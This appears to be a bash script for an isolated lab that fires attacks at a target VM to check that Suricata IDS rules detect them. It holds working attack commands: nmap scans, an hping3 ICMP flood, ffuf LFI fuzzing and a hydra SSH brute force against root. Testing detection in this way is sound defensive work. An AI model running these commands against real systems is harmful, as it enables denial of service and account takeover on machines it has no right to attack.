#!/usr/bin/env bash
# Attack simulation run from VM-Attacker (10.0.1.10) against VM-Target (10.0.2.30).
#
# LAB USE ONLY: run these commands solely against machines you own inside an
# isolated lab network. Always target the PRIVATE address so traffic is routed
# through VM-Suricata (10.0.2.20) and inspected.
set -euo pipefail

TARGET="${TARGET:-10.0.2.30}"
SECLISTS="${SECLISTS:-$HOME/SecLists}"

echo "[1] SYN stealth scan + service detection   -> ET SCAN, PROJET10 sid:9001002"
sudo nmap -Pn -sS -sV -p 1-1000 "$TARGET"

echo "[2] Aggressive scan (OS detection, NSE)    -> ET SCAN NSE, PROJET10 sid:9001002"
nmap -A -T4 "$TARGET"

echo "[3] ICMP flood for 10 s                    -> PROJET10 sid:9001001"
sudo timeout 10 hping3 --icmp --flood "$TARGET" || true

echo "[4] LFI fuzzing with ffuf                  -> PROJET10 sid:9001003"
ffuf -u "http://$TARGET/?page=FUZZ" -w "$SECLISTS/Fuzzing/LFI/LFI-Jhaddix.txt" -mc 200

echo "[5] SSH brute force                        -> PROJET10 sid:9001004"
hydra -l root \
  -P "$SECLISTS/Passwords/Common-Credentials/xato-net-10-million-passwords-1000000.txt" \
  "ssh://$TARGET" -t 4
